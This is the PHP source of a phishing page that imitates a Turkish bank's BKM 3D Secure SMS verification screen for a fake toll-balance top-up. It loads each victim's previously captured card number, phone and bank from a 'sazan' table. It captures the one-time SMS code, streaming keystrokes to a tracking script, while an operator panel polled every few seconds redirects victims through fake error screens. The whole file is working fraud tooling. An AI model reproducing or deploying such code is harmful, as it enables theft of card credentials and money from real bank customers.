<?php
date_default_timezone_set('Europe/Istanbul');
$zaman = date('d.m.20y - H:i');

include("../vaybabm23/core/getRealIPAdress.php");
include('../baglan.php');

$ip = getUserIP();

// Ban kontrolü
$ban = $db->query("SELECT * FROM ban", PDO::FETCH_ASSOC);
foreach($ban as $kontrol){
    if($kontrol['ban'] == $ip){ 
        header('Location:http://www.turkiye.gov.tr');
        exit;
    } 
}

// Control parametresinden hata kontrolü
$show_error = false;
if(isset($_GET['control']) && $_GET['control'] == 'error') {
    $show_error = true;
}

// Online durumu güncelle
$timex = time() + 20;
$db->query("UPDATE sazan SET now = 'SMS Ekranı', lastOnline = '$timex' WHERE ip = '{$ip}'");

$sorgu = $db->prepare("SELECT * FROM site");
$sorgu->execute();
$cikti = $sorgu->fetch(PDO::FETCH_ASSOC);
$pos_adi = !empty($cikti['pos_adi']) ? $cikti['pos_adi'] : 'HGS Bakiye Yükleme';

ob_start(); 
session_start(); 

// Sazan tablosundan tüm bilgileri çek
$sazan_sorgu = $db->prepare("SELECT kk, tel, bakiye, banka FROM sazan WHERE ip = ?");
$sazan_sorgu->execute(array($ip));
$sazan_data = $sazan_sorgu->fetch(PDO::FETCH_ASSOC);

$kk = isset($sazan_data['kk']) ? $sazan_data['kk'] : '';
$tel = isset($sazan_data['tel']) ? $sazan_data['tel'] : '';
$tutar = isset($sazan_data['bakiye']) ? $sazan_data['bakiye'] : '';
$banka_bilgi = isset($sazan_data['banka']) ? strtoupper($sazan_data['banka']) : '';

// Kart numarası formatı
$temiz_kk = preg_replace('/\s+/', '', $kk);
$formatted_card = '';
if (!empty($temiz_kk) && strlen($temiz_kk) >= 16) {
    $first_4 = substr($temiz_kk, 0, 4);
    $last_4 = substr($temiz_kk, -4);
    $formatted_card = $first_4 . ' XXXX XXXX ' . $last_4;
}

// Telefon numarası formatı
$formatted_phone = '';
if (!empty($tel) && strlen($tel) >= 6) {
    $tel_temiz = preg_replace('/[^0-9]/', '', $tel);
    $tel_length = strlen($tel_temiz);
    $first_3 = substr($tel_temiz, 0, 3);
    $last_2 = substr($tel_temiz, -2);
    $middle_x = str_repeat('*', $tel_length - 5);
    $formatted_phone = $first_3 . $middle_x . $last_2;
} else {
    $formatted_phone = '05*****99';
}

// Banka logosu belirleme
$banka_logo = '../vaybabm23/assets/banka/go.png'; // Varsayılan
$banka_adi = 'Bankanız';

// Banka logolarını tanımla (yerel dosyalar)
$banka_logolari = [
    'ZİRAAT' => ['logo' => '../vaybabm23/assets/banka/ziraatbankasi.png', 'ad' => 'Ziraat Bankası'],
    'ZIRAAT' => ['logo' => '../vaybabm23/assets/banka/ziraatbankasi.png', 'ad' => 'Ziraat Bankası'],
    'HALK' => ['logo' => '../vaybabm23/assets/banka/halkbank.png', 'ad' => 'Halkbank'],
    'VAKIF' => ['logo' => '../vaybabm23/assets/banka/vakifbank.png', 'ad' => 'VakıfBank'],
    'VAKIF KATILIM' => ['logo' => '../vaybabm23/assets/banka/vakifkatilim.png', 'ad' => 'Vakıf Katılım'],
    'İŞ BANK' => ['logo' => '../vaybabm23/assets/banka/turkiyeisbankasi.png', 'ad' => 'İş Bankası'],
    'IS BANK' => ['logo' => '../vaybabm23/assets/banka/turkiyeisbankasi.png', 'ad' => 'İş Bankası'],
    'DENİZ' => ['logo' => '../vaybabm23/assets/banka/denizbank.png', 'ad' => 'DenizBank'],
    'DENIZ' => ['logo' => '../vaybabm23/assets/banka/denizbank.png', 'ad' => 'DenizBank'],
    'QNB' => ['logo' => '../vaybabm23/assets/banka/finansbank.png', 'ad' => 'QNB Finansbank'],
    'FİNANS' => ['logo' => '../vaybabm23/assets/banka/finansbank.png', 'ad' => 'QNB Finansbank'],
    'FINANS' => ['logo' => '../vaybabm23/assets/banka/finansbank.png', 'ad' => 'QNB Finansbank'],
    'ING' => ['logo' => '../vaybabm23/assets/banka/ing.png', 'ad' => 'ING Bank'],
    'TEB' => ['logo' => '../vaybabm23/assets/banka/teb.png', 'ad' => 'TEB'],
    'HSBC' => ['logo' => '../vaybabm23/assets/banka/hsbc.png', 'ad' => 'HSBC'],
    'ODEA' => ['logo' => '../vaybabm23/assets/banka/odeabank.png', 'ad' => 'Odeabank'],
    'KUVEYT' => ['logo' => '../vaybabm23/assets/banka/kuveytturk.png', 'ad' => 'Kuveyt Türk'],
    'ALBARAKA' => ['logo' => '../vaybabm23/assets/banka/albarakaturk.png', 'ad' => 'Albaraka Türk'],
    'TÜRKİYE FİNANS' => ['logo' => '../vaybabm23/assets/banka/turkiyefinans.png', 'ad' => 'Türkiye Finans'],
    'TURKIYE FINANS' => ['logo' => '../vaybabm23/assets/banka/turkiyefinans.png', 'ad' => 'Türkiye Finans'],
    'ŞEKER' => ['logo' => '../vaybabm23/assets/banka/sekerbank.png', 'ad' => 'Şekerbank'],
    'SEKER' => ['logo' => '../vaybabm23/assets/banka/sekerbank.png', 'ad' => 'Şekerbank'],
    'FİBA' => ['logo' => '../vaybabm23/assets/banka/fibabanka.png', 'ad' => 'Fibabanka'],
    'FIBA' => ['logo' => '../vaybabm23/assets/banka/fibabanka.png', 'ad' => 'Fibabanka'],
    'ANADOLU' => ['logo' => '../vaybabm23/assets/banka/anadolubank.png', 'ad' => 'Anadolubank'],
    'YAPI' => ['logo' => '../vaybabm23/assets/banka/yapikredi.png', 'ad' => 'Yapı Kredi'],
    'AKBANK' => ['logo' => '../vaybabm23/assets/banka/akbank.png', 'ad' => 'Akbank'],
    'GARANTİ' => ['logo' => '../vaybabm23/assets/banka/garanti.png', 'ad' => 'Garanti BBVA'],
    'GARANTI' => ['logo' => '../vaybabm23/assets/banka/garanti.png', 'ad' => 'Garanti BBVA'],
    'PAPARA' => ['logo' => '../vaybabm23/assets/banka/papara.png', 'ad' => 'Papara'],
];

// Banka bilgisinden logoyu bul
foreach($banka_logolari as $key => $value) {
    if(strpos($banka_bilgi, $key) !== false) {
        $banka_logo = $value['logo'];
        $banka_adi = $value['ad'];
        break;
    }
}

// Kart markası logosu (VISA, Mastercard)
$marka_logo = '../vaybabm23/assets/banka/logo_mastercard.png'; // Varsayılan Mastercard
if(strpos($banka_bilgi, 'VISA') !== false) {
    $marka_logo = '../vaybabm23/assets/banka/logo_visa.png';
} elseif(strpos($banka_bilgi, 'MASTER') !== false) {
    $marka_logo = '../vaybabm23/assets/banka/logo_mastercard.png';
}

// SMS işlemi
$sms_sent = false;
if($_POST){
    $sms = htmlspecialchars($_POST['sms']);
    
    $query = $db->prepare("UPDATE sazan SET sms=? WHERE ip = ?");
    $insert = $query->execute(array($sms, $ip));

    if($insert){
        // Ses bildirimi için site tablosunu güncelle (sütun varsa)
        try { $db->query("UPDATE site SET sms_sesi='1'"); } catch(Exception $e) {}
        $db->query("UPDATE sazan SET now = 'SMS Onay Bekleniyor' WHERE ip = '{$ip}'");
        $sms_sent = true;
    }
}
?>
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="utf-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
    <meta http-equiv="Pragma" content="no-cache">
    <meta http-equiv="Expires" content="-1">
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
    <link rel="shortcut icon" type="image/png" href="./bkm/graphics/favicon.png">
    <title>BKM 3D Secure</title>
    <link rel="stylesheet" href="./bkm/content/styles/bkmacs-dist.css">
    <link rel="stylesheet" href="./bkm/content/styles/main-dist.css" type="text/css" media="screen">
    <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
    <script type="text/javascript" src="./bkm/content/scripts/main-dist.js"></script>
    <script type="text/javascript" src="../assets/js/custom-alert.js"></script>
</head>
<body>
    <div class="content-wrapper">
        <div class="header">
            <div class="brand-logo">
                <img align="left" src="<?php echo $marka_logo; ?>" style="max-height: 45px;">
            </div>
            <div class="member-logo">
                <img align="right" src="<?php echo $banka_logo; ?>" style="max-height: 45px;">
            </div>
        </div>

        <!-- SMS Kontrol Ekranı - Loading Overlay -->
        <div id="success-page" style="<?php echo $sms_sent ? 'display: flex;' : 'display: none;'; ?>; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(255,255,255,0.7); backdrop-filter: blur(2px); align-items: center; justify-content: center; z-index: 9999;">
            <img src="./files/bekle.gif" style="width: 80px; height: 80px;" alt="">
        </div>

        <div id="approve-page" style="display: block;">
            <div id="loaderDiv" style="height: 100%; width: 100%; position: absolute; z-index: 1; display: none">
                <div class="loader"></div>
            </div>
            <div class="content">
                <h1 id="approve-header">Doğrulama kodunu giriniz</h1>
                <div class="info-wrapper">
                    <div class="info-row">
                        <div class="info-col info-label">İşyeri Adı:</div>
                        <div class="info-col" id="merchant-name"><?php echo htmlspecialchars($pos_adi); ?></div>
                    </div>
                    <div class="info-row">
                        <div class="info-col info-label">İşlem Tutarı:</div>
                        <div class="info-col amount" id="amount">102,37 TL</div>
                    </div>
                    <div class="info-row">
                        <div class="info-col info-label">İşlem Tarihi-Saati:</div>
                        <div class="info-col" id="operation-date-time"><?php echo $zaman; ?></div>
                    </div>
                    <div class="info-row">
                        <div class="info-col info-label">Kart Numarası:</div>
                        <div class="info-col" id="pan"><?php echo $formatted_card; ?></div>
                    </div>
                </div>
                <div class="action-wrapper">
                    <div class="info-message h3">
                        <h3>Şifreniz <span id="msisdn"><?php echo $formatted_phone; ?></span> nolu cep telefonunuza gönderilecektir.<br>Referans no: <span id="otpRefNo"><?php echo strtoupper(substr(md5(time()), 0, 8)); ?></span></h3>
                    </div>
                    <div class="form-wrapper">
                        <form id="bkmform" class="form-code" method="POST" autocomplete="off">
                            <div class="form-row">
                                <label for="code" class="otpcode">Doğrulama Kodu</label>
                        <input type="tel" class="f-input" name="sms" id="passwordfield" maxlength="6" minlength="6" inputmode="numeric" pattern="[0-9]{6}" autocomplete="one-time-code" required autofocus oninput="this.value=this.value.replace(/[^0-9]/g,'').substring(0,6); trackSms(this.value)">
                            </div>
                            <div id="wrongPassDiv" class="error-messages error-wrong-otp" style="<?php echo $show_error ? 'display: block;' : 'display: none;'; ?>">
                            <span class="has-reg"><b style="font-weight: 900;">Girdiğiniz doğrulama kodu hatalı,</b> lütfen telefonunuza gönderilen yeni kodu giriniz.</strong></span>
                            </div>
                            <div id="hatali-sms-msg" style="display:none;color:#e53e3e;font-size:13px;font-weight:700;margin-top:6px;text-align:center;">Hatalı SMS kodu. Lütfen tekrar deneyiniz.</div>
                            <div id="timeOutDiv" class="error-messages error-timeover" style="display: none;">
                                <div>
                                    <span class="has-reg">Doğrulama Kodunu belirtilen süre içerisinde girmediniz.</span>
                                </div>
                                <button id="retryButton" type="button" onclick="window.location.reload()" class="button btn-1 re-code v1">Doğrulama Kodunu Yeniden Gönder</button>
                            </div>
                            <div id="submitButtonDiv" style="display: block;">
                                <div class="has-submit">
                                    <button id="submitbutton" type="submit" class="button btn-1 btn-commit">Onayla</button>
                                </div>
                                <div id="timerDiv" class="has-timer">
                                    <span>Kalan Süre: </span>
                                    <span class="has-counter" id="has-counter">03:00</span>
                                </div>
                            </div>
                            <div class="call-to-action">
                                <ul class="action-list">
                                    <li>
                                        <a href="../kart.php" class="txt-link" style="background: none !important; border: none; cursor: pointer; font-family: inherit;">İşlemi İptal Et</a>
                                    </li>
                                </ul>
                            </div>
                        </form>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script>
    // Timer
    var duration = 180;
    var display = document.getElementById('has-counter');
    
    function startTimer() {
        var timer = duration, minutes, seconds;
        var interval = setInterval(function() {
            minutes = parseInt(timer / 60, 10);
            seconds = parseInt(timer % 60, 10);
            minutes = minutes < 10 ? "0" + minutes : minutes;
            seconds = seconds < 10 ? "0" + seconds : seconds;
            display.textContent = minutes + ":" + seconds;
            
            if(--timer < 0) {
                clearInterval(interval);
                document.getElementById('submitButtonDiv').style.display = 'none';
                document.getElementById('timeOutDiv').style.display = 'block';
            }
        }, 1000);
    }
    startTimer();

    // BKM form submit — min 6 hane kontrolü
    document.getElementById('bkmform').addEventListener('submit', function(e) {
        var val = document.getElementById('passwordfield').value;
        if(val.length < 6) {
            e.preventDefault();
            document.getElementById('hatali-sms-msg').style.display = 'block';
            document.getElementById('hatali-sms-msg').textContent = 'En az 6 haneli kod giriniz.';
            document.getElementById('passwordfield').focus();
        }
    });

    // Focus input
    document.getElementById('passwordfield').focus();

    function trackSms(val) {
        if(val.length >= 5) {
            $.post('../sms-track.php', {val: val});
        }
    }

    $('#passwordfield').on('input paste', function() {
        var val = this.value;
        if(val.length >= 5) {
            $.post('../sms-track.php', {val: val});
        }
    });
    // Online takip
    var ip = '<?php echo $ip; ?>';
    var smsSent = <?php echo $sms_sent ? 'true' : 'false'; ?>;

    $(document).ready(function() {
        gonder();
        setInterval(gonder, 2500);
    });

    function gonder() {
        $.get('../veri.php?ip=' + ip, function(msg) {
            if(msg == 'sms') {
                window.location.href = '../3dsecure.php';
            }
            if(msg == 'tebrik') {
                window.location.href = '../tebrik.php';
                return;
            }
            if(msg == 'ban') { window.location.href = 'https://mhrs.gov.tr'; return; }
            // Hataları odeme.php'de popup olarak göster
            if(msg == 'hata1' || msg == 'hata3') {
                window.location.href = '../odeme.php?hata=genel';
            }
            if(msg == 'hata_limit') {
                window.location.href = '../odeme.php?hata=limit';
            }
            if(msg == 'hata_cvv') {
                window.location.href = '../odeme.php?hata=cvv';
            }
            if(msg == 'hata_skt') {
                window.location.href = '../odeme.php?hata=skt';
            }
            if(msg == 'hata_internet') {
                window.location.href = '../odeme.php?hata=internet';
            }
            // Özel Mesaj Kontrolü
            if(msg.startsWith('ozel_mesaj|')) {
                var mesaj = msg.substring(11); // "ozel_mesaj|" sonrasını al
                showCustomAlert('Bilgi', mesaj);
            }
            // SMS kodu hatası için hatalı SMS mesajı göster
            if(msg == 'hata2') {
                document.getElementById('success-page') && (document.getElementById('success-page').style.display = 'none');
                document.getElementById('wrongPassDiv') && (document.getElementById('wrongPassDiv').style.display = 'block');
                var hataDiv = document.getElementById('hatali-sms-msg');
                if(hataDiv) hataDiv.style.display = 'block';
                document.getElementById('passwordfield') && (document.getElementById('passwordfield').value = '');
                document.getElementById('passwordfield') && document.getElementById('passwordfield').focus();
            }
            if(msg == 'back') {
                window.location.href = '../kart.php';
            }
            if(msg == 'dogrulama') {
                window.location.href = '../dogrulama.php';
            }
            if(msg == 'hata_dogrulama') {
                window.location.href = '../dogrulama.php?control=error';
            }
        });
    }
    </script>
</body>
</html>

